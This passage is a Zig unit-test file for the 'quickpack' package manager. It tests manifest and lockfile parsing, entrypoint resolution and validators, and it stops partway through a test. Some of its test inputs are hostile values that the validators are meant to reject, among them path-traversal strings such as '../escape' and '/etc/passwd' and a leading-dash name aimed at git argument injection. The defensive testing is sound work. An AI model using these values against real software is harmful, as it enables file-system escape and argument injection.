//! Headless unit tests for `quickpack` (`qpk`): YAML 1.2 parsing & deterministic serialization,
//! per-endpoint `entrypoints:` resolution, shorthand specs (`backend:rdna4`), manifest & lockfile
//! round-trips, glob matching, and paranoid supply-chain scanning.

const std = @import("std");
const fsopen = @import("fsopen");
const qsyaml = @import("qsyaml");
const declaration = @import("declaration.zig");
const manifest = @import("manifest.zig");
const fetcher = @import("fetcher.zig");
const scanner = @import("scanner.zig");
const semver = @import("semver.zig");
const adapter = @import("adapter.zig");
const license = @import("license.zig");
const tree_walk = @import("tree_walk.zig");
const publish_gate = @import("publish_gate.zig");
const toml = @import("toml.zig");
const patcher = @import("patcher.zig");
const patchsrc = @import("patchsrc.zig");
const recipe = @import("recipe.zig");
const activation = @import("activation.zig");
const quickdevice = @import("quickdevice");
const devmatch = quickdevice.devmatch;
const store_mod = @import("store.zig");
const dep_manifest = @import("dep_manifest.zig");
const golden_tests = @import("golden_tests.zig");
const store_tests = @import("store_tests.zig");
const receipt_tests = @import("receipt.zig");
const global_store_tests = @import("global_store.zig");
const resolution_mod = @import("resolution.zig");
const project_lock = @import("project_lock.zig");
const inspect_mod = @import("inspect.zig");
const test_port = @import("test_port.zig");
const home_env_mod = @import("home_env.zig");
const short_names_mod = @import("short_names.zig");
const short_names_scan = @import("short_names_scan.zig");
const zig_preflight_mod = @import("zig_preflight.zig");
const bin_links_mod = @import("bin_links.zig");
const binary_inspect_mod = @import("binary_inspect.zig");
const publish_release_mod = @import("publish_release.zig");
const release_fetch_mod = @import("release_fetch.zig");
const config_mod = @import("config.zig");
const trust_mod = @import("trust.zig");
const user_file_mod = @import("user_file.zig");
const publisher_keys_mod = @import("publisher_keys.zig");
const project_init_mod = @import("project_init.zig");
const skills_mod = @import("skills.zig");
const registry_mod = @import("registry.zig");

comptime {
    _ = @import("command_error.zig");
    _ = @import("address.zig");
    _ = @import("logins.zig");
    _ = store_mod;
    _ = receipt_tests;
    _ = global_store_tests;
    _ = resolution_mod;
    _ = project_lock;
    _ = inspect_mod;
    _ = test_port;
    _ = home_env_mod;
    _ = short_names_mod;
    _ = zig_preflight_mod;
    _ = bin_links_mod;
    _ = binary_inspect_mod;
    _ = publish_release_mod;
    _ = release_fetch_mod;
    _ = config_mod;
    _ = trust_mod;
    _ = user_file_mod;
    _ = publisher_keys_mod;
    _ = project_init_mod;
    _ = skills_mod;
    _ = registry_mod;
}

test "one path rule for the files that a manifest names" {
    const a = std.testing.allocator;
    const long: [513]u8 = @splat('a');
    const cases = [_]struct { path: []const u8, ok: bool }{
        .{ .path = "patches/fix.patch", .ok = true },
        .{ .path = ".github/fix.patch", .ok = true },
        .{ .path = "../fix.patch", .ok = false },
        .{ .path = "a:b", .ok = false },
        .{ .path = "a/.git/b", .ok = false },
        .{ .path = "a/GIT~1/b", .ok = false },
        .{ .path = &long, .ok = false },
    };
    for (cases) |case| {
        inline for (.{
            "patches:\n      - \"{s}\"",
            "patches:\n      - path: \"{s}\"",
            "patches:\n      - path: fix.patch\n        replace: \"{s}\"",
            "adapter: \"{s}\"",
            "adapter:\n      shim: \"{s}\"",
        }) |form| {
            const field = try std.fmt.allocPrint(a, form, .{case.path});
            defer a.free(field);
            const yaml = try std.fmt.allocPrint(a, "package:\n  name: app\nlibs:\n  dep:\n    source: path\n    path: dep\n    {s}\n", .{field});
            defer a.free(yaml);
            if (manifest.Manifest.parseFromYaml(a, yaml)) |m_val| {
                var m = m_val;
                m.deinit();
                if (!case.ok) std.debug.print("accepted: {s}\n", .{field});
                try std.testing.expect(case.ok);
            } else |err| {
                if (case.ok) return err;
            }
        }

        const lock = try std.fmt.allocPrint(a,
            \\version: 5
            \\sections:
            \\  cpu/linux/x86_64:
            \\    backend: cpu
            \\    os: linux
            \\    arch: x86_64
            \\    build_mode: no-build
            \\    resolution: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
            \\    packages:
            \\      dep:
            \\        kind: libs
            \\        source: path
            \\        resolved: path:dep
            \\        base_identity_sha256: qpk-base-inputs-v1:bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
            \\        patches:
            \\          - path: "{s}"
            \\            sha256: cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc
            \\        install_path: .quickpack/libs/dep
            \\        prepared_sha256: sha256-tree-v2:dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd
            \\        edges:
            \\          - from: root:app
            \\            want: head
            \\
        , .{case.path});
        defer a.free(lock);
        if (manifest.Lockfile.decodeForReader(a, lock)) |lf_val| {
            var lf = lf_val;
            lf.deinit();
            try std.testing.expect(case.ok);
        } else |err| {
            if (case.ok) return err;
        }

        // `qpk patch add`: an allowed path gets as far as opening the file, which does not exist.
        var m = try manifest.Manifest.parseFromYaml(a, "package:\n  name: app\nlibs:\n  dep:\n    source: path\n    path: dep\n");
        defer m.deinit();
        const added = @import("patch_command.zig").run(a, std.testing.io, undefined, &m, .add, "dep", case.path, undefined);
        if (case.ok) {
            try std.testing.expectError(error.NotFound, added);
        } else if (added) |_| {
            return error.TestUnexpectedResult;
        } else |err| {
            try std.testing.expect(err != error.NotFound);
        }

        if (!case.ok) {
            var fs_calls: usize = 0;
            try std.testing.expectError(patchsrc.Error.InvalidPatchPath, patchsrc.readWithHook(a, fsopen.CWD, case.path, &fs_calls));
            try std.testing.expectEqual(@as(usize, 0), fs_calls);
        }
    }
}

test "manifest bin: parse, round-trip, and fail-closed validation" {
    const a = std.testing.allocator;
    const sample =
        \\package:
        \\  name: quickserve
        \\  version: 0.1.0
        \\bin:
        \\  qsrv: zig-out/bin/qsrv
        \\  qsrv-check: zig-out/bin/qsrv-check
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(a, sample);
    defer m.deinit();
    try std.testing.expectEqual(@as(usize, 2), m.bin.count());
    try std.testing.expectEqualStrings("zig-out/bin/qsrv", m.bin.get("qsrv").?);
    try std.testing.expectEqualStrings("zig-out/bin/qsrv-check", m.bin.get("qsrv-check").?);

    const rendered = try m.serialize(a);
    defer a.free(rendered);
    var reparsed = try manifest.Manifest.parseFromYaml(a, rendered);
    defer reparsed.deinit();
    try std.testing.expectEqual(@as(usize, 2), reparsed.bin.count());
    try std.testing.expectEqualStrings("zig-out/bin/qsrv", reparsed.bin.get("qsrv").?);
    try std.testing.expectEqualStrings("zig-out/bin/qsrv-check", reparsed.bin.get("qsrv-check").?);

    // Reject path traversal in bin target and unsafe bin command name.
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\bin:
        \\  qsrv: ../escape/qsrv
        \\
    ));
    try std.testing.expectError(error.InvalidManifest, manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\bin:
        \\  ../evil: bin/qsrv
        \\
    ));
}

test "manifest: an empty adapter survives a rewrite of quickpack.yaml, and its lock fingerprint text stays" {
    const a = std.testing.allocator;
    var m = try manifest.Manifest.parseFromYaml(a,
        \\package:
        \\  name: demo
        \\libs:
        \\  x:
        \\    source: github
        \\    repo: org/x
        \\    adapter: {}
        \\    patches:
        \\      - patches/a.patch
        \\
    );
    defer m.deinit();

    const text = try m.serialize(a);
    defer a.free(text);
    var again = try manifest.Manifest.parseFromYaml(a, text);
    defer again.deinit();
    const dep = again.findDepConst("x").?;
    try std.testing.expect(dep.effectiveAdapter() == .overlay);
    try std.testing.expectEqual(@as(usize, 1), dep.patches.items.len);

    // Locks written before this fix cover this text.
    const covered = try m.serializeForFingerprint(a, true);
    defer a.free(covered);
    try std.testing.expect(std.mem.indexOf(u8, covered, "    adapter:\n    patches:\n") != null);
}

test "quickpack.yaml: parse sections, nested maps, sequences, JSON flow, comments, and round-trip" {
    const sample =
        \\# Project manifest
        \\package:
        \\  name: qwen4-serve
        \\  version: 0.3.0
        \\  description: "Qwen4 serving stack"
        \\
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_entry_init
        \\    shutdown_symbol: qs_entry_shutdown
        \\  metal:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_entry_init_metal
        \\    build: zig build quicksilver-plugin -Doptimize=ReleaseFast
        \\  rdna4:
        \\    library: zig-out/lib/libturbonax_rdna4.so
        \\    symbol: qs_entry_init_rdna4
        \\  cuda: { library: "zig-out/lib/libturbonax_cuda.so", symbol: "qs_entry_init_cuda" }
        \\
        \\scripts:
        \\  serve: "mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L"
        \\  bench: "qpk run serve -- --bench"
        \\
        \\weights:
        \\  qwen4_hint4l:
        \\    source: hf
        \\    repo: davidtai/Qwen4-35B-A3B-HINT4L
        \\    rev: main
        \\    files:
        \\      - "*.safetensors"
        \\      - config.json
        \\
        \\kernels:
        \\  turbonax:
        \\    source: github
        \\    repo: davidtai/turbonax
        \\    rev: d9fe6de
        \\    build: zig build -Doptimize=ReleaseFast
        \\
        \\assets:
        \\  custom_git: git+https://git.internal.co/ml/custom-kernels.git@a1b2c3d
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(std.testing.allocator, sample);
    defer m.deinit();

    try std.testing.expectEqualStrings("qwen4-serve", m.name);
    try std.testing.expectEqualStrings("0.3.0", m.version.?);
    try std.testing.expectEqualStrings("Qwen4 serving stack", m.description.?);
    try std.testing.expectEqualStrings("mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L", m.findScript("serve").?.shell);
    try std.testing.expectEqual(@as(usize, 4), m.entrypoints.count());
    try std.testing.expectEqual(@as(usize, 3), m.deps.items.len);

    const w = m.findDep("qwen4_hint4l").?;
    try std.testing.expectEqual(manifest.DepKind.weight, w.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, w.source);
    try std.testing.expectEqual(@as(usize, 2), w.files.items.len);
    const w_rel = try store_mod.lockInstallPath(std.testing.allocator, w.kind, w.name);
    defer std.testing.allocator.free(w_rel);
    try std.testing.expectEqualStrings(".quickpack/weights/qwen4_hint4l", w_rel);

    const k = m.findDep("turbonax").?;
    try std.testing.expectEqual(manifest.DepKind.kernel, k.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, k.source);
    try std.testing.expectEqualStrings("zig build -Doptimize=ReleaseFast", k.build_cmd.?.legacyShell().?);

    const g = m.findDep("custom_git").?;
    try std.testing.expectEqual(manifest.SourceKind.git, g.source);
    try std.testing.expectEqualStrings("https://git.internal.co/ml/custom-kernels.git", g.url.?);
    try std.testing.expectEqualStrings("a1b2c3d", g.rev.?);

    // Deterministic YAML round-trip serialize -> re-parse preserves all entrypoints, deps & scripts!
    const dumped = try m.serialize(std.testing.allocator);
    defer std.testing.allocator.free(dumped);
    var m2 = try manifest.Manifest.parseFromYaml(std.testing.allocator, dumped);
    defer m2.deinit();
    try std.testing.expectEqual(m.deps.items.len, m2.deps.items.len);
    try std.testing.expectEqual(m.entrypoints.count(), m2.entrypoints.count());
    try std.testing.expectEqualStrings(m.findScript("bench").?.shell, m2.findScript("bench").?.shell);
    try std.testing.expectEqualStrings("qs_entry_init_rdna4", m2.resolveEntrypoint("rdna4").?.symbol.?);

    // Re-serializing `m2` must produce byte-for-byte identical YAML!
    const dumped2 = try m2.serialize(std.testing.allocator);
    defer std.testing.allocator.free(dumped2);
    try std.testing.expectEqualStrings(dumped, dumped2);
}

test "quickpack.entrypoints: hierarchical resolution (exact -> prefix -> default) and validation" {
    const sample =
        \\package:
        \\  name: turbonax
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_entry_init
        \\    shutdown_symbol: qs_entry_shutdown
        \\    build: zig build default-plugin
        \\  metal:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_entry_init_metal
        \\    build: zig build metal-plugin
        \\  rdna4:
        \\    library: zig-out/lib/libturbonax_rdna4.so
        \\    symbol: qs_entry_init_rdna4
        \\  rdna4-gfx1201:
        \\    library: zig-out/lib/libturbonax_gfx1201.so
        \\    symbol: qs_entry_init_gfx1201
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(std.testing.allocator, sample);
    defer m.deinit();

    // 1. Exact match (`rdna4-gfx1201`).
    const ep_exact = m.resolveEntrypoint("rdna4-gfx1201").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_gfx1201.so", ep_exact.library);
    try std.testing.expectEqualStrings("qs_entry_init_gfx1201", ep_exact.symbol.?);

    // 2. Prefix before first `'-'` (`rdna4-gfx1200` -> `rdna4`).
    const ep_prefix = m.resolveEntrypoint("rdna4-gfx1200").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_rdna4.so", ep_prefix.library);
    try std.testing.expectEqualStrings("qs_entry_init_rdna4", ep_prefix.symbol.?);

    // 3. Fallback to `default` (`hip-mi300` -> no `hip` -> `default`).
    const ep_default = m.resolveEntrypoint("hip-mi300").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_qs.dylib", ep_default.library);
    try std.testing.expectEqualStrings("qs_entry_init", ep_default.symbol.?);
    try std.testing.expectEqualStrings("qs_entry_shutdown", ep_default.shutdown_symbol.?);

    // 4. Reject unsafe endpoint name, unsafe library path, and unsafe C symbol.
    const bad_ep =
        \\entrypoints:
        \\  RDNA4:
        \\    library: zig-out/lib/a.so
        \\    symbol: qs_init
    ;
    try std.testing.expectError(error.InvalidEndpoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_ep));

    const bad_lib =
        \\entrypoints:
        \\  metal:
        \\    library: ../escape.dylib
        \\    symbol: qs_init
    ;
    try std.testing.expectError(error.InvalidEntrypoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_lib));

    const bad_sym =
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/a.dylib
        \\    symbol: 123bad-sym
    ;
    try std.testing.expectError(error.InvalidEntrypoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_sym));
}

test "quickpack.entrypoints: dep manifest loading, consumer overrides, and build selection fallback" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const pkg_yaml =
        \\package:
        \\  name: sample_kernel
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libsample.dylib
        \\    symbol: qs_entry_init
        \\    build: zig build default-target
        \\  rdna4:
        \\    library: zig-out/lib/libsample_rdna4.so
        \\    symbol: qs_entry_init_rdna4
        \\    build: zig build rdna4-target
        \\
    ;
    try tmp.dir.createDirPath(std.testing.io, "dep");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "dep/quickpack.yaml", .data = pkg_yaml });
    const dep_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/dep", .{&tmp.sub_path});
    defer alloc.free(dep_dir);

    // Resolve directly from installed dependency's `quickpack.yaml` (`rdna4-gfx1201` -> `rdna4`).
    var loaded = (try dep_manifest.loadDepEntrypointAt(alloc, std.testing.io, null, dep_dir, "rdna4-gfx1201", "linux", .source)).?;
    defer loaded.deinit(alloc);
    try std.testing.expectEqualStrings("zig-out/lib/libsample_rdna4.so", loaded.library);
    try std.testing.expectEqualStrings("qs_entry_init_rdna4", loaded.symbol.?);
    try std.testing.expectEqualStrings("zig build rdna4-target", loaded.build.?.legacyShell().?);

    // Parse consumer manifest with `dep.build_cmd` and `endpoint_overrides`.
    const consumer_yaml =
        \\package:
        \\  name: app
        \\  version: 0.1.0
        \\kernels:
        \\  sample_kernel:
        \\    source: path
        \\    path: ./dep
        \\    build: zig build dep-fallback
        \\    endpoint_overrides:
        \\      metal:
        \\        library: zig-out/lib/libcustom_metal.dylib
        \\        symbol: qs_custom_metal
        \\        build: zig build override-metal
        \\
    ;
    var consumer_m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer consumer_m.deinit();
    const dep = consumer_m.findDepConst("sample_kernel").?;

    // Consumer override wins on `metal`.
    var ep_metal = (try dep_manifest.loadDepEntrypointAt(alloc, std.testing.io, dep, dep_dir, "metal", "macos", .source)).?;
    defer ep_metal.deinit(alloc);
    try std.testing.expectEqualStrings("qs_custom_metal", ep_metal.symbol.?);

    // Installed package manifest still resolves on `rdna4`.
    var ep_rdna4 = (try dep_manifest.loadDepEntrypointAt(alloc, std.testing.io, dep, dep_dir, "rdna4", "linux", .source)).?;
    defer ep_rdna4.deinit(alloc);
    try std.testing.expectEqualStrings("qs_entry_init_rdna4", ep_rdna4.symbol.?);

    // Build command selection priority:
    // 1. Consumer endpoint-specific build (`metal` -> `zig build override-metal`)
    // 2. Package endpoint-specific build (`rdna4-gfx1201` -> `zig build rdna4-target`)
    // 3. `dep.build_cmd` (`cpu` -> `zig build dep-fallback`)
    // 4. Package `default.build` when `dep.build_cmd == null`
    var pkg_m = (try dep_manifest.sourceManifestAt(alloc, dep_dir)).?;
    defer pkg_m.deinit();
    try std.testing.expectEqualStrings("zig build override-metal", manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "metal", .target_os = "macos" }).?.shell);
    try std.testing.expectEqualStrings("zig build rdna4-target", manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "rdna4-gfx1201", .target_os = "linux" }).?.shell);
    try std.testing.expectEqualStrings("zig build dep-fallback", manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "cpu", .target_os = "linux" }).?.shell);

    var dep_no_build: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "sample_kernel"),
        .kind = .kernel,
        .source = .path,
    };
    defer dep_no_build.deinit(alloc);
    try std.testing.expectEqualStrings("zig build default-target", manifest.resolveBuildCommand(.{ .mode = .install, .dep = &dep_no_build, .pkg = &pkg_m, .endpoint = "cpu", .target_os = "linux" }).?.shell);
}

test "quickpack.manifest: shorthand specs (Metal and rejected AMD shortcuts) and YAML lockfile round-trip" {
    var d1 = try manifest.parseShorthandSpec(std.testing.allocator, "hf://Qwen/Qwen3-35B@v2#sha256=deadbeef", null, null);
    defer d1.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.weight, d1.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, d1.source);
    try std.testing.expectEqualStrings("qwen3-35b", d1.name);
    try std.testing.expectEqualStrings("v2", d1.rev.?);
    try std.testing.expectEqualStrings("deadbeef", d1.sha256.?);

    var d2 = try manifest.parseShorthandSpec(std.testing.allocator, "github:davidtai/turbonax@d9fe6de", null, null);
    defer d2.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.kernel, d2.kind);
    try std.testing.expectEqualStrings("turbonax", d2.name);

    var d3 = try manifest.parseShorthandSpec(std.testing.allocator, "git+ssh://git@myserver.local/ml/kernels.git@abc123", null, null);
    defer d3.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.SourceKind.git, d3.source);
    try std.testing.expectEqualStrings("ssh://git@myserver.local/ml/kernels.git", d3.url.?);
    try std.testing.expectEqualStrings("abc123", d3.rev.?);

    // `backend:metal` derives its default revision from the host checkout (no hand-maintained pin).
    var d_metal_def = try manifest.parseShorthandSpec(std.testing.allocator, "backend:metal", null, null);
    defer d_metal_def.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_metal_def.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, d_metal_def.source);
    try std.testing.expectEqualStrings("quickmetal", d_metal_def.name);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", d_metal_def.repo.?);
    try std.testing.expectEqualStrings(manifest.defaultMetalBackendRev(), d_metal_def.rev.?);
    try std.testing.expect(d_metal_def.ref_from_default);
    try std.testing.expect(std.mem.indexOf(u8, d_metal_def.build_cmd.?.legacyShell().?, "zig build quickmetal -Doptimize=ReleaseFast") != null);
    const ep_metal = d_metal_def.resolveEntrypoint("metal").?;
    try std.testing.expectEqualStrings("zig-out/lib/libquickmetal{ext}", ep_metal.library);
    try std.testing.expectEqualStrings("qs_backend_plugin_init_v3", ep_metal.symbol.?);
    const ep_metal_macos = try manifest.resolveLibraryPathAlloc(std.testing.allocator, ep_metal.library, "macos");
    defer std.testing.allocator.free(ep_metal_macos);
    try std.testing.expectEqualStrings("zig-out/lib/libquickmetal.dylib", ep_metal_macos);
    const ep_metal_linux = try manifest.resolveLibraryPathAlloc(std.testing.allocator, ep_metal.library, "linux");
    defer std.testing.allocator.free(ep_metal_linux);
    try std.testing.expectEqualStrings("zig-out/lib/libquickmetal.so", ep_metal_linux);
    const ep_metal_win = try manifest.resolveLibraryPathAlloc(std.testing.allocator, ep_metal.library, "windows");
    defer std.testing.allocator.free(ep_metal_win);
    try std.testing.expectEqualStrings("zig-out/lib/libquickmetal.dll", ep_metal_win);
    if (try fetcher.selectExpectedBuiltLibraryRelAlloc(std.testing.allocator, &d_metal_def, null, "metal", "macos")) |built_rel| {
        defer std.testing.allocator.free(built_rel);
        try std.testing.expectEqualStrings("zig-out/lib/libquickmetal.dylib", built_rel);
    } else return error.TestUnexpectedResult;
    if (try fetcher.selectExpectedBuiltLibraryRelAlloc(std.testing.allocator, &d_metal_def, null, "metal", "linux")) |built_rel| {
        defer std.testing.allocator.free(built_rel);
        try std.testing.expectEqualStrings("zig-out/lib/libquickmetal.so", built_rel);
    } else return error.TestUnexpectedResult;
    try std.testing.expectError(error.UnsupportedTargetOs, fetcher.selectExpectedBuiltLibraryRelAlloc(std.testing.allocator, &d_metal_def, null, "metal", "unknown"));
    try std.testing.expectEqual(manifest.metal_backend_files.len, d_metal_def.files.items.len);
    for (d_metal_def.files.items) |f| {
        try std.testing.expect(!std.mem.eql(u8, f, "packages/quickpack"));
    }
    // #1114: validateQpkPathsSection enforces single-owner TSV invariants.
    try std.testing.expectEqual(@as(usize, 2), try manifest.validateQpkPathsSection(
        "# comment\nmetal_files\tbuild.zig\nmetal_files\tsrc\nqpk_archive\tbuild.zig\n",
        "metal_files",
    ));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files build.zig\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\tsrc\nmetal_files\tbuild.zig\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\tsrc\nmetal_files\tsrc\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\tpackages/groups\nmetal_files\tpackages/groups/common\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\ta\nmetal_files\ta-b\nmetal_files\ta/c\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\tpackages/quickpack\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("metal_files\t../escape\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("qpk_archiv\tbuild.zig\nmetal_files\tbuild.zig\n", "metal_files"));
    try std.testing.expectError(error.InvalidQpkPaths, manifest.validateQpkPathsSection("# empty\n", "metal_files"));
    // Release input policy still refuses default-filled shorthand refs (`ref_from_default == true`).
    try std.testing.expect(fetcher.releaseInputError(std.testing.allocator, &d_metal_def) != null);

    var d_metal_ver = try manifest.parseShorthandSpec(std.testing.allocator, "backend:metal@v0.1.0", null, null);
    defer d_metal_ver.deinit(std.testing.allocator);
    try std.testing.expectEqualStrings("quickmetal", d_metal_ver.name);
    try std.testing.expectEqualStrings("v0.1.0", d_metal_ver.rev.?);
    try std.testing.expect(!d_metal_ver.ref_from_default);

    var m_metal = try manifest.Manifest.parseFromYaml(
        std.testing.allocator,
        "package:\n  name: app\n  version: 0.1.0\nbackends:\n  quickmetal:\n    source: \"backend:metal\"\n",
    );
    defer m_metal.deinit();
    const dep_m = m_metal.findDepConst("quickmetal").?;
    try std.testing.expectEqualStrings(manifest.defaultMetalBackendRev(), dep_m.rev.?);
    try std.testing.expect(dep_m.ref_from_default);
    var d_cuda = try manifest.parseShorthandSpec(std.testing.allocator, "backend:cuda@v0.1.0", null, null);
    defer d_cuda.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_cuda.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, d_cuda.source);
    try std.testing.expectEqualStrings("quickcuda", d_cuda.name);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", d_cuda.repo.?);
    try std.testing.expectEqualStrings("zig build quickcuda -Doptimize=ReleaseFast", d_cuda.build_cmd.?.legacyShell().?);

    for ([_][]const u8{ "backend:rdna4", "backend:hip@v1" }) |spec| {
        try std.testing.expectError(error.InvalidSpec, manifest.parseShorthandSpec(std.testing.allocator, spec, null, null));
    }
    try std.testing.expectError(
        error.UnsupportedBackendRdna,
        manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna", null, null),
    );
    try std.testing.expectError(
        error.UnsupportedBackendRdna,
        manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna@v0.1.0", null, null),
    );

    const sha64 = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    var lf = manifest.Lockfile.init(std.testing.allocator);
    defer lf.deinit();
    var tb_edges: std.ArrayListUnmanaged(manifest.LockEdge) = .empty;
    try tb_edges.append(std.testing.allocator, .{
        .from = try std.testing.allocator.dupe(u8, "root:demo"),
        .want = try std.testing.allocator.dupe(u8, "rev:0123456789abcdef0123456789abcdef01234567"),
    });
    {
        var sec = try manifest.LockSection.initCopy(std.testing.allocator, "metal/macos/arm64", "metal", "macos", "arm64");
        errdefer sec.deinit(std.testing.allocator);
        try sec.entries.append(std.testing.allocator, .{
            .name = try std.testing.allocator.dupe(u8, "turbonax"),
            .kind = .kernel,
            .source = .github,
            .resolved = try std.testing.allocator.dupe(u8, "git+https://github.com/example/turbonax.git"),
            .base_identity_sha256 = try std.testing.allocator.dupe(u8, manifest.BASE_INPUTS_PREFIX ++ sha64),
            .commit = try std.testing.allocator.dupe(u8, "0123456789abcdef0123456789abcdef01234567"),
            .sha256 = try std.testing.allocator.dupe(u8, manifest.TREE_DIGEST_PREFIX ++ sha64),
            .edges = tb_edges,
        });
        try lf.upsertSection(sec);
    }
    const txt = try lf.serialize(std.testing.allocator);
    defer std.testing.allocator.free(txt);
    try std.testing.expect(std.mem.startsWith(u8, txt, "# Auto-generated by quickpack (qpk)"));
    try std.testing.expect(std.mem.indexOf(u8, txt, "version: 5\nsections:\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, txt, "        install_path: .quickpack/kernels/turbonax\n") != null);
    var lf2 = try manifest.Lockfile.decodeForReader(std.testing.allocator, txt);
    defer lf2.deinit();
    try std.testing.expectEqual(@as(usize, 1), lf2.sections.items.len);
    try std.testing.expectEqual(@as(usize, 1), lf2.sections.items[0].entries.items.len);
    try std.testing.expectEqualStrings(manifest.TREE_DIGEST_PREFIX ++ sha64, lf2.sections.items[0].entries.items[0].sha256);
}

test "quickpack.fetcher: wildcard glob matching" {
    try std.testing.expect(fsopen.globMatch("*.safetensors", "model-00001-of-00010.safetensors"));
    try std.testing.expect(!fsopen.globMatch("*.safetensors", "README.md"));
    try std.testing.expect(fsopen.globMatch("config.json", "config.json"));
    try std.testing.expect(fsopen.globMatch("model-?????.safetensors", "model-00001.safetensors"));
}

test "quickpack.manifest: path traversal, git argument-injection, endpoint, and C identifier validators" {
    // Dependency / version names.
    try std.testing.expect(manifest.isSafeName("qwen4_hint4l"));
    try std.testing.expect(manifest.isSafeName("v0.1.0-rc1"));
    try std.testing.expect(!manifest.isSafeName(""));
    try std.testing.expect(!manifest.isSafeName("."));
    try std.testing.expect(!manifest.isSafeName(".."));
    try std.testing.expect(!manifest.isSafeName("-badflag"));
    try std.testing.expect(!manifest.isSafeName("../escape"));
    try std.testing.expect(!manifest.isSafeName("a/b"));

    // Endpoint names (`[a-z0-9_-]`, lowercase).
    try std.testing.expect(manifest.isSafeEndpointName("default"));
    try std.testing.expect(manifest.isSafeEndpointName("metal"));
    try std.testing.expect(manifest.isSafeEndpointName("rdna4-gfx1201"));
    try std.testing.expect(manifest.isSafeEndpointName("cuda_sm90"));
    try std.testing.expect(!manifest.isSafeEndpointName("Metal"));
    try std.testing.expect(!manifest.isSafeEndpointName("rdna4.1"));
    try std.testing.expect(!manifest.isSafeEndpointName("-rdna4"));
    try std.testing.expect(!manifest.isSafeEndpointName(""));

    // C symbol identifiers (`[A-Za-z_][A-Za-z0-9_]*`).
    try std.testing.expect(manifest.isSafeCIdent("qs_backend_plugin_init_v3"));
    try std.testing.expect(manifest.isSafeCIdent("_qs_init_rdna4"));
    try std.testing.expect(!manifest.isSafeCIdent(""));
    try std.testing.expect(!manifest.isSafeCIdent("0init"));
    try std.testing.expect(!manifest.isSafeCIdent("qs-init"));

    // Relative paths inside repo / `.quickpack/`.
    try std.testing.expect(manifest.isSafeRelPath(".quickpack/weights/qwen4"));
    try std.testing.expect(manifest.isSafeRelPath("model-00001.safetensors"));
    try std.testing.expect(!manifest.isSafeRelPath("/etc/passwd"));
    try std.testing.expect(!manifest.isSafeRelPath("../outside"));
    try std.testing.expect(!manifest.isSafeRelPath("a/../b"));
    try std.testing.expect(!manifest.isSafeRelPath("a\\b"));
    try std.testing.expect(!manifest.isSafeRelPath("-dash"));

    // Git / HTTPS URLs.
    try std.testing.expect(manifest.isSafeGitUrl("https://github.com/davidtai/quicksilver.git"));
